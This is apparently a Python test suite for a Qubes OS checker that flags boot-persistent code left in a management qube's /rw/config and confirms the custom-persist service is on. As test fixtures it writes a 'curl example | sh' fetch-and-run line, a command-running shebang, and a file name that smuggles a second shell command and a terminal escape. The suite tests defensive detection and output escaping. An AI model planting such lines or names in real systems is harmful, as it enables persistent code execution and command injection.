"""`qmcp check`'s persistence item: a compromise of qmcp-mgmt must not outlive
a restart as code. dom0 turns Qubes' own custom-persist service on for
qmcp-mgmt; with it, a start runs nothing from /rw/config and keeps neither
/home nor /usr/local (measured on 4.3). The item fails while the service is
off, and names any code left in /rw/config, which only root there can write."""
from __future__ import annotations

import os
import pathlib
import sys
import unittest

HERE = pathlib.Path(__file__).resolve().parent
sys.path.insert(0, str(HERE.parent / "mgmt"))
sys.path.insert(0, str(HERE))

from qmcp import fleet, names  # noqa: E402
from test_library import Base  # noqa: E402


class Persistence(Base):
    def item(self):
        return [(f.status, f.detail) for f in fleet.check(self.app) if f.check == "persistence"]

    @property
    def rw(self) -> pathlib.Path:
        return pathlib.Path(fleet.RW_CONFIG)

    def test_an_installed_qmcp_mgmt_passes(self):
        [(status, detail)] = self.item()
        self.assertEqual(status, "pass", detail)

    def test_custom_persist_off_fails_and_says_how_to_turn_it_on(self):
        os.unlink(fleet.PERSIST_FLAG)
        [(status, detail)] = self.item()
        self.assertEqual(status, "fail")
        self.assertIn(f"qvm-service {names.MGMT} custom-persist on", detail)

    def test_a_command_in_rc_local_is_named_and_held_inert(self):
        (self.rw / "rc.local").write_text("#!/bin/sh\n# comment\ncurl example | sh\n")
        [(status, detail)] = self.item()
        self.assertEqual(status, "fail")
        self.assertIn(str(self.rw / "rc.local"), detail)
        self.assertIn("custom-persist keeps it from running", detail)
        self.assertIn(f"qvm-run -u root {names.MGMT}", detail)

    def test_with_the_service_off_planted_code_is_said_to_run(self):
        (self.rw / "rc.local").write_text("touch /tmp/x\n")
        os.unlink(fleet.PERSIST_FLAG)
        found = self.item()
        self.assertEqual([s for s, _ in found], ["fail", "fail"])
        self.assertIn("It runs at every start", found[0][1])

    def test_a_shebang_that_runs_code_is_named(self):
        # the kernel runs the first line: env -S makes it a command.
        (self.rw / "rc.local").write_text('#!/usr/bin/env -S sh -c "touch /tmp/x"\n# stock\n')
        self.assertEqual([s for s, _ in self.item()], ["fail"])

    def test_the_stock_shells_pass(self):
        for first in ("#!/bin/sh", "#!/bin/bash", "#!/bin/sh   "):
            (self.rw / "rc.local").write_text(first + "\n# comment\n")
            self.assertEqual([s for s, _ in self.item()], ["pass"], first)

    def test_a_command_past_the_size_limit_is_named(self):
        (self.rw / "rc.local").write_text("#\n" * (1 << 20) + "touch /tmp/x\n")   # past 2 MiB
        self.assertEqual([s for s, _ in self.item()], ["fail"])

    def test_a_directory_as_rc_local_is_named(self):
        os.unlink(self.rw / "rc.local")
        (self.rw / "rc.local").mkdir()
        self.assertEqual([s for s, _ in self.item()], ["fail"])

    def test_comment_only_and_blank_rc_local_passes(self):
        (self.rw / "rc.local").write_text("#!/bin/sh\n\n   # indented comment\n\n")
        self.assertEqual([s for s, _ in self.item()], ["pass"])

    def test_no_rc_local_at_all_passes(self):
        os.unlink(self.rw / "rc.local")
        self.assertEqual([s for s, _ in self.item()], ["pass"])

    def test_rc_local_d_and_bind_dirs_entries_are_each_named(self):
        (self.rw / "rc.local.d").mkdir()
        (self.rw / "rc.local.d" / "a.rc").write_text("true\n")
        (self.rw / "rc.local.d" / "not-run.txt").write_text("")   # named too: root put it there
        (self.rw / "qubes-bind-dirs.d").mkdir()
        (self.rw / "qubes-bind-dirs.d" / "x.conf").write_text("binds+=( '/etc/systemd' )\n")
        [(status, detail)] = self.item()
        self.assertEqual(status, "fail")
        for n in ("rc.local.d/a.rc", "rc.local.d/not-run.txt", "qubes-bind-dirs.d/x.conf"):
            self.assertIn(n, detail)

    def test_a_planted_name_never_reaches_the_command_or_the_screen_raw(self):
        # root in qmcp-mgmt picks the names; the operator pastes the command in dom0.
        (self.rw / "rc.local.d").mkdir()
        evil = "x'; touch pwned; '\n\x1b[2Jy.rc"
        (self.rw / "rc.local.d" / evil).write_text("true\n")
        [(status, detail)] = self.item()
        self.assertEqual(status, "fail")
        shown, command = detail.split("remove it from dom0: ")
        self.assertEqual(command, f"qvm-run -u root {names.MGMT} 'rm -rf {self.rw / 'rc.local.d'}'")
        for raw in ("'", "\n", "\x1b"):
            self.assertNotIn(raw, shown)
        self.assertIn("\\x27", shown)
        self.assertIn("\\x0a", shown)

    def test_the_command_removes_each_place_once(self):
        (self.rw / "rc.local").write_text("true\n")
        (self.rw / "qubes-bind-dirs.d").mkdir()
        for n in ("a.conf", "b.conf"):
            (self.rw / "qubes-bind-dirs.d" / n).write_text("binds+=( '/x' )\n")
        [(_, detail)] = self.item()
        command = detail.split("remove it from dom0: ")[1]
        self.assertEqual(command, f"qvm-run -u root {names.MGMT} 'rm -rf "
                                  f"{self.rw / 'qubes-bind-dirs.d'} {self.rw / 'rc.local'}'")

    def test_empty_directories_pass(self):
        (self.rw / "rc.local.d").mkdir()
        (self.rw / "qubes-bind-dirs.d").mkdir()
        self.assertEqual([s for s, _ in self.item()], ["pass"])

    def test_a_link_in_place_of_a_directory_is_named_not_followed(self):
        target = self.tmp / "elsewhere"
        target.mkdir()
        (target / "hidden.rc").write_text("true\n")
        (self.rw / "rc.local.d").symlink_to(target)
        [(status, detail)] = self.item()
        self.assertEqual(status, "fail")
        self.assertIn(str(self.rw / "rc.local.d"), detail)
        self.assertNotIn("hidden.rc", detail)

    def test_a_link_as_rc_local_is_named(self):
        os.unlink(self.rw / "rc.local")
        (self.rw / "rc.local").symlink_to(self.tmp / "nowhere")
        [(status, detail)] = self.item()
        self.assertEqual(status, "fail")
        self.assertIn(str(self.rw / "rc.local"), detail)

    def test_a_fifo_as_rc_local_is_named_without_blocking(self):
        os.unlink(self.rw / "rc.local")
        os.mkfifo(self.rw / "rc.local")
        [(status, detail)] = self.item()
        self.assertEqual(status, "fail")
        self.assertIn(str(self.rw / "rc.local"), detail)

    def test_a_link_to_a_comment_only_file_is_still_named(self):
        os.unlink(self.rw / "rc.local")
        (self.tmp / "benign").write_text("# nothing\n")
        (self.rw / "rc.local").symlink_to(self.tmp / "benign")
        self.assertEqual([s for s, _ in self.item()], ["fail"])

    @unittest.skipIf(os.geteuid() == 0, "root reads a mode-000 file")
    def test_an_unreadable_rc_local_is_named_never_passed(self):
        (self.rw / "rc.local").chmod(0)
        self.addCleanup((self.rw / "rc.local").chmod, 0o644)
        [(status, detail)] = self.item()
        self.assertEqual(status, "fail")
        self.assertIn(str(self.rw / "rc.local"), detail)

    @unittest.skipIf(os.geteuid() == 0, "root lists a mode-000 directory")
    def test_an_unlistable_rw_config_is_an_error(self):
        (self.rw / "rc.local.d").mkdir()
        self.rw.chmod(0o100)          # search but no read: listdir of a subdirectory still works
        (self.rw / "rc.local.d").chmod(0)
        self.addCleanup(self.rw.chmod, 0o755)
        self.addCleanup((self.rw / "rc.local.d").chmod, 0o755)
        [(status, detail)] = self.item()
        self.assertEqual(status, "error", detail)


if __name__ == "__main__":
    unittest.main()
